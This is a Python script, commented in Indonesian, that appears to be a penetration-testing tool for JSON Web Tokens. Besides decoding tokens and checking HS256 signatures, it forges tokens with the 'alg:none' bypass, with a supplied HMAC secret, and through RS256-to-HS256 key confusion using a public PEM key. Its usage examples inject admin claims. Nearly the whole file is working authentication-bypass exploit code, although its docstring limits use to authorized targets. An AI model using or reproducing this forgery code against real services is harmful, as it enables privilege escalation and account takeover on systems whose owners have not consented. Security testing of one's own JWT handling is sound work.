#!/usr/bin/env python3
"""jwt_lab.py — uji JWT secara lokal: decode, forge alg:none, dan RS256->HS256 confusion.

Tidak pernah mengirim permintaan ke jaringan. Semua keluaran hanya untuk dipakai
terhadap target yang kita punya izin menguji.

Contoh:
    python3 jwt_lab.py --token "$TOKEN"
    python3 jwt_lab.py --token "$TOKEN" --forge none
    python3 jwt_lab.py --token "$TOKEN" --forge hs256 --secret 'secret123'
    python3 jwt_lab.py --confuse --pem jwks_pub.pem --claims '{"sub":"admin","role":"admin"}'
    python3 jwt_lab.py --verify --secret 'secret123' --token "$TOKEN"

Kode keluar: 0 = perintah berhasil dijalankan (bukan berarti token sah),
2 = argumen salah.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import sys
import time


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def unb64u(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def decode(tok: str) -> tuple[dict, dict, bytes]:
    parts = tok.strip().split(".")
    if len(parts) < 2:
        raise SystemExit("token tidak berbentuk header.payload[.sig]")
    try:
        head = json.loads(unb64u(parts[0]))
        body = json.loads(unb64u(parts[1]))
    except Exception as e:  # noqa: BLE001
        raise SystemExit(f"gagal decode: {e}")
    sig = unb64u(parts[2]) if len(parts) > 2 and parts[2] else b""
    return head, body, sig


def sign_hs256(head: dict, body: dict, key: bytes) -> str:
    head = dict(head)
    head["alg"] = "HS256"
    h = b64u(json.dumps(head, separators=(",", ":")).encode())
    p = b64u(json.dumps(body, separators=(",", ":")).encode())
    sig = hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64u(sig)}"


def forge_none(head: dict, body: dict, empty_sig: bool) -> str:
    head = dict(head)
    head["alg"] = "none"
    h = b64u(json.dumps(head, separators=(",", ":")).encode())
    p = b64u(json.dumps(body, separators=(",", ":")).encode())
    return f"{h}.{p}." if empty_sig else f"{h}.{p}"


def main() -> int:
    ap = argparse.ArgumentParser(description="Lab JWT lokal (decode/forge/confuse/verify)")
    ap.add_argument("--token", help="token JWT yang mau dibaca/diubah")
    ap.add_argument("--claims", default="", help='JSON klaim pengganti, mis. \'{"sub":"admin"}\'')
    ap.add_argument("--forge", choices=["none", "hs256"], help="buat token baru")
    ap.add_argument("--secret", default="", help="secret HMAC (untuk --forge hs256 / --verify)")
    ap.add_argument("--pem", default="", help="berkas public key PEM untuk --confuse")
    ap.add_argument("--confuse", action="store_true", help="RS256->HS256 pakai isi PEM sebagai secret")
    ap.add_argument("--verify", action="store_true", help="verifikasi tanda tangan HS256")
    ap.add_argument("--empty-sig", action="store_true", help="alg:none dengan signature kosong (default: tanpa titik ekor)")
    args = ap.parse_args()

    if not any([args.token, args.forge, args.confuse]):
        ap.print_help()
        return 2

    if args.token:
        head, body, sig = decode(args.token)
        print(f"alg      : {head.get('alg')}")
        print(f"typ/kid  : {head.get('typ')} / {head.get('kid')}")
        for k in ("iss", "aud", "sub", "exp", "iat", "nbf"):
            if k in body:
                v = body[k]
                if k in ("exp", "iat", "nbf") and isinstance(v, int):
                    sisa = v - int(time.time())
                    v = f"{v} ({'sisa ' + str(sisa) + 's' if k == 'exp' else 'epoch'})"
                print(f"{k:9}: {v}")
        print(f"sig len  : {len(sig)} byte")
        print("payload  :", json.dumps(body, ensure_ascii=False)[:400])

    claims = {}
    if args.claims:
        try:
            claims = json.loads(args.claims)
        except Exception as e:  # noqa: BLE001
            raise SystemExit(f"--claims bukan JSON: {e}")

    if args.confuse:
        if not args.pem:
            raise SystemExit("--confuse butuh --pem <public key PEM>")
        base_head, base_body = ({"alg": "HS256", "typ": "JWT"}, {})
        if args.token:
            h0, b0, _ = decode(args.token)
            base_head = {k: v for k, v in h0.items() if k not in ("alg",)}
            base_body = b0
        base_body.update(claims)
        key = open(args.pem, "rb").read()
        print("\n# HS256-confusion: secret = isi berkas PEM; 200 di endpoint = confusion hidup")
        print(sign_hs256(base_head, base_body, key))

    if args.forge == "none":
        h0, b0 = ({"typ": "JWT"}, {})
        if args.token:
            h0, b0, _ = decode(args.token)
        b0.update(claims)
        print("\nalg:none token:")
        print(forge_none(h0, b0, args.empty_sig))

    if args.forge == "hs256":
        if not args.secret:
            raise SystemExit("--forge hs256 butuh --secret")
        h0, b0 = ({"typ": "JWT"}, {})
        if args.token:
            h0, b0, _ = decode(args.token)
        b0.update(claims)
        print("\nHS256 token:")
        print(sign_hs256(h0, b0, args.secret.encode()))

    if args.verify:
        if not (args.secret and args.token):
            raise SystemExit("--verify butuh --secret dan --token")
        h, p, s = args.token.split(".")[:3]
        want = hmac.new(args.secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
        got = unb64u(s)
        print("\nverifikasi HS256:", "COCOK" if hmac.compare_digest(want, got) else "TIDAK COCOK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
